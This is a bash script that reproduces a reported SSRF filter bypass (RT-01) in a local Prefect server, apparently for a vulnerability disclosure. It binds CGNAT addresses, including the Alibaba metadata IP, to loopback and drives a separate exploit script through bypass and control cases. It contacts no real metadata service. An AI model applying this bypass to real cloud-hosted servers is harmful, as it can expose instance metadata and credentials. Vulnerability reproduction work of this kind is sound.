#!/usr/bin/env bash
# End-to-end reproduction for Prefect RT-01.
#
# Starts an isolated, unauthenticated self-hosted Prefect server from source,
# binds the CGNAT test addresses to loopback for the duration of the run, and
# executes four cases:
#   1. RT-01: 100.100.100.200 with allow_private_urls=false -> executed
#   2. RT-01: 100.64.0.1     with allow_private_urls=false -> executed
#   3. RT-02: 127.0.0.1      with allow_private_urls=true  -> executed
#   4. Control: 127.0.0.1    with allow_private_urls=false -> blocked
#
# The script is local-lab only. It never contacts a real metadata service.
# It requires Linux, Python, and either root or Docker (for adding the two
# loopback /32 addresses). If the addresses are already present, no privilege
# is needed to add them (cleanup only removes addresses this script added).

set -euo pipefail

PINNED_COMMIT="9b541bce1baf48c1cfb4807a258a740aa813fc12"
PINNED_VERSION="3.9.0"
DOCKER_IMAGE="${DOCKER_IMAGE:-alpine:3.20}"

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
if [[ "$(basename -- "$(dirname -- "$SCRIPT_DIR")")" == "cve-submission" ]]; then
    REPO_ROOT="$(cd -- "$SCRIPT_DIR/../.." && pwd)"
else
    REPO_ROOT="$(cd -- "$SCRIPT_DIR/.." && pwd)"
fi
EXPLOIT="$SCRIPT_DIR/exploit_ssrf.py"
SOURCE="${PREFECT_SRC:-}"
OUTDIR="${OUTDIR:-$PWD/rt01-repro-output}"
PORT="${PREFECT_PORT:-4299}"
RUN_RT02=1

usage() {
    cat <<'USAGE'
Usage: pocs/reproduce_rt01.sh [options]

Options:
  --source DIR       Prefect source checkout (default: PREFECT_SRC env var, a
                     sibling ../prefect-audit checkout, or a shallow clone of
                     commit 9b541bce1baf48c1cfb4807a258a740aa813fc12)
  --port PORT        Local Prefect API port (default: 4299)
  --outdir DIR       Output directory (default: ./rt01-repro-output)
  --skip-rt02        Skip the informational default allow_private_urls=true case
  -h, --help         Show this help

Requires Linux and Python. Python 3.12 was used for the recorded evidence.
Docker (or root) is required only if the two loopback addresses are not
already configured. No external metadata service is contacted.
USAGE
}

while [[ $# -gt 0 ]]; do
    case "$1" in
        --source)   SOURCE="${2:?--source needs a directory}"; shift 2 ;;
        --port)     PORT="${2:?--port needs a number}"; shift 2 ;;
        --outdir)   OUTDIR="${2:?--outdir needs a directory}"; shift 2 ;;
        --skip-rt02) RUN_RT02=0; shift ;;
        -h|--help)  usage; exit 0 ;;
        *) echo "Unknown option: $1" >&2; usage >&2; exit 2 ;;
    esac
done

if [[ ! -f "$EXPLOIT" ]]; then
    echo "ERROR: missing $EXPLOIT" >&2
    exit 1
fi
if ! command -v ip >/dev/null 2>&1; then
    echo "ERROR: 'ip' (iproute2) is required" >&2
    exit 1
fi

mkdir -p -- "$OUTDIR"
OUTDIR="$(cd -- "$OUTDIR" && pwd)"
RUN_DIR="$(mktemp -d "$OUTDIR/run.XXXXXX")"

if [[ -z "$SOURCE" ]]; then
    if [[ -d "$REPO_ROOT/../prefect-audit/.git" ]]; then
        SOURCE="$REPO_ROOT/../prefect-audit"
    else
        SOURCE="$RUN_DIR/prefect-src"
        echo "[*] Cloning Prefect commit $PINNED_COMMIT into $SOURCE"
        git init -q "$SOURCE"
        git -C "$SOURCE" remote add origin https://github.com/PrefectHQ/prefect.git
        git -C "$SOURCE" fetch --depth 1 origin "$PINNED_COMMIT"
        git -C "$SOURCE" checkout -q FETCH_HEAD
    fi
fi

if [[ ! -d "$SOURCE" || ! -f "$SOURCE/src/prefect/utilities/urls.py" ]]; then
    echo "ERROR: '$SOURCE' is not a Prefect source checkout" >&2
    exit 1
fi
SOURCE="$(cd -- "$SOURCE" && pwd)"
ACTUAL_COMMIT="$(git -C "$SOURCE" rev-parse HEAD 2>/dev/null || echo unknown)"
echo "[*] Source: $SOURCE @ $ACTUAL_COMMIT"
if [[ "$ACTUAL_COMMIT" != "$PINNED_COMMIT" ]]; then
    echo "[!] Note: recorded evidence used $PINNED_COMMIT ($PINNED_VERSION); continuing with supplied source." >&2
fi

if [[ -n "${PYTHON_BIN:-}" ]]; then
    BASE_PY="$PYTHON_BIN"
elif command -v python3.12 >/dev/null 2>&1; then
    BASE_PY="python3.12"
else
    BASE_PY="python3"
fi
if ! command -v "$BASE_PY" >/dev/null 2>&1; then
    echo "ERROR: $BASE_PY not found" >&2
    exit 1
fi
echo "[*] Host Python: $("$BASE_PY" -c 'import platform; print(platform.python_version())')"
if ! "$BASE_PY" -c 'import sys; raise SystemExit(0 if sys.version_info[:2] == (3, 12) else 1)'; then
    echo "[!] Recorded evidence used Python 3.12; continuing with non-3.12 interpreter." >&2
fi

if [[ -x "$SOURCE/.venv/bin/python" ]] && "$SOURCE/.venv/bin/python" -c 'import prefect' >/dev/null 2>&1; then
    PY="$SOURCE/.venv/bin/python"
    PREFECT_BIN="$SOURCE/.venv/bin/prefect"
    echo "[*] Using existing venv: $SOURCE/.venv"
else
    VENV="$RUN_DIR/venv"
    echo "[*] Creating venv and installing Prefect from source (may take a few minutes)"
    "$BASE_PY" -m venv "$VENV"
    "$VENV/bin/python" -m pip install --quiet --upgrade pip
    "$VENV/bin/python" -m pip install --quiet -e "$SOURCE"
    PY="$VENV/bin/python"
    PREFECT_BIN="$VENV/bin/prefect"
fi
echo "[*] Prefect: $("$PY" -c 'import prefect; print(prefect.__version__)')"

if ! "$PY" -c 'import socket,sys; s=socket.socket(); s.bind(("127.0.0.1", int(sys.argv[1]))); s.close()' "$PORT" 2>/dev/null; then
    echo "ERROR: port $PORT is already in use; pass --port with a free port" >&2
    exit 1
fi

addr_present() {
    local out
    out="$(ip -brief addr show dev lo 2>/dev/null || true)"
    [[ "$out" == *"$1/32"* ]]
}

USE_DOCKER=0
NEED_ADDR=0
for addr in 100.100.100.200 100.64.0.1; do
    addr_present "$addr" || NEED_ADDR=1
done
if (( NEED_ADDR && EUID != 0 )); then
    if command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then
        USE_DOCKER=1
    else
        echo "ERROR: cannot add loopback aliases: run as root, install/start Docker, or pre-add" >&2
        echo "       100.100.100.200/32 and 100.64.0.1/32 to lo yourself." >&2
        exit 1
    fi
fi

run_ip() {
    if (( USE_DOCKER )); then
        docker run --rm --net=host --cap-add NET_ADMIN "$DOCKER_IMAGE" ip "$@"
    else
        ip "$@"
    fi
}

ADDED_ADDRS=()
SERVER_PID=""

cleanup() {
    set +e
    if [[ -n "$SERVER_PID" ]]; then
        kill -TERM -- "-$SERVER_PID" 2>/dev/null || kill -TERM "$SERVER_PID" 2>/dev/null
        for _ in $(seq 1 30); do
            kill -0 "$SERVER_PID" 2>/dev/null || break
            sleep 0.1
        done
        kill -KILL -- "-$SERVER_PID" 2>/dev/null || kill -KILL "$SERVER_PID" 2>/dev/null
    fi
    if (( ${#ADDED_ADDRS[@]} )); then
        for addr in "${ADDED_ADDRS[@]}"; do
            if addr_present "$addr"; then
                run_ip addr del "$addr/32" dev lo >/dev/null 2>&1
            fi
        done
    fi
}
trap cleanup EXIT INT TERM

for addr in 100.100.100.200 100.64.0.1; do
    if ! addr_present "$addr"; then
        echo "[*] Adding loopback alias $addr/32"
        run_ip addr add "$addr/32" dev lo >/dev/null
        ADDED_ADDRS+=("$addr")
    fi
done

API="http://127.0.0.1:$PORT/api"
export PREFECT_HOME="$RUN_DIR/prefect-home"
export PREFECT_API_DATABASE_CONNECTION_URL="sqlite+aiosqlite:///$RUN_DIR/prefect.db"
export PREFECT_SERVER_ANALYTICS_ENABLED=false
export PREFECT_API_URL="$API"
unset PREFECT_SERVER_API_AUTH_STRING PREFECT_API_AUTH_STRING PREFECT_API_KEY

echo "[*] Starting isolated Prefect server on 127.0.0.1:$PORT"
if command -v setsid >/dev/null 2>&1; then
    setsid "$PREFECT_BIN" server start --host 127.0.0.1 --port "$PORT" --no-ui \
        >"$RUN_DIR/prefect-server.log" 2>&1 &
else
    "$PREFECT_BIN" server start --host 127.0.0.1 --port "$PORT" --no-ui \
        >"$RUN_DIR/prefect-server.log" 2>&1 &
fi
SERVER_PID=$!

ready() {
    "$PY" -c 'import sys, urllib.request; urllib.request.urlopen(sys.argv[1], timeout=2).read()' \
        "$API/ready" >/dev/null 2>&1
}

for i in $(seq 1 120); do
    if ready; then
        echo "[+] Server ready after ${i}s"
        break
    fi
    if ! kill -0 "$SERVER_PID" 2>/dev/null; then
        echo "ERROR: Prefect server exited during startup; see $RUN_DIR/prefect-server.log" >&2
        tail -n 80 "$RUN_DIR/prefect-server.log" >&2 || true
        exit 1
    fi
    if (( i == 120 )); then
        echo "ERROR: Prefect server not ready after 120s; see $RUN_DIR/prefect-server.log" >&2
        tail -n 80 "$RUN_DIR/prefect-server.log" >&2 || true
        exit 1
    fi
    sleep 1
done

FAILED=0
run_case() {
    local name="$1"
    shift
    local out="$RUN_DIR/$name.json"
    local err="$RUN_DIR/$name.err"
    echo "[*] $name"
    if "$PY" "$EXPLOIT" --prefect-url "$API" "$@" >"$out" 2>"$err"; then
        echo "[PASS] $name"
        "$PY" - "$out" <<'PY'
import json, sys
result = json.load(open(sys.argv[1], encoding="utf-8"))
hits = result.get("listener_hits", [])
event = result.get("action_executed") or result.get("action_failed") or {}
payload = event.get("payload", {})
body = payload.get("response_body", "")
action = "executed" if result.get("action_executed") else "failed"
clients = ",".join(sorted({h.get("client", "?") for h in hits})) or "-"
print(f"       listener_hits={len(hits)} client={clients} action={action} response_body={body[:160]!r}")
PY
    else
        echo "[FAIL] $name (see $out and $err)" >&2
        sed -n '1,80p' "$err" >&2 || true
        FAILED=$((FAILED + 1))
    fi
}

run_case "01-rt01-alibaba-100.100.100.200" \
    --bind-host 100.100.100.200 --allow-private-urls false --expect executed
run_case "02-rt01-cgnat-100.64.0.1" \
    --bind-host 100.64.0.1 --allow-private-urls false --expect executed
if (( RUN_RT02 )); then
    run_case "03-rt02-default-allow-loopback" \
        --bind-host 127.0.0.1 --allow-private-urls true --expect executed
fi
run_case "04-control-loopback-blocked" \
    --bind-host 127.0.0.1 --allow-private-urls false --expect blocked

echo
echo "Artifacts: $OUTDIR"
echo "This run: $RUN_DIR"
echo "Server log: $RUN_DIR/prefect-server.log"
if (( FAILED > 0 )); then
    echo "RESULT: FAIL ($FAILED case(s))"
    exit 1
fi
echo "RESULT: PASS — end-to-end RT-01 reproduced"
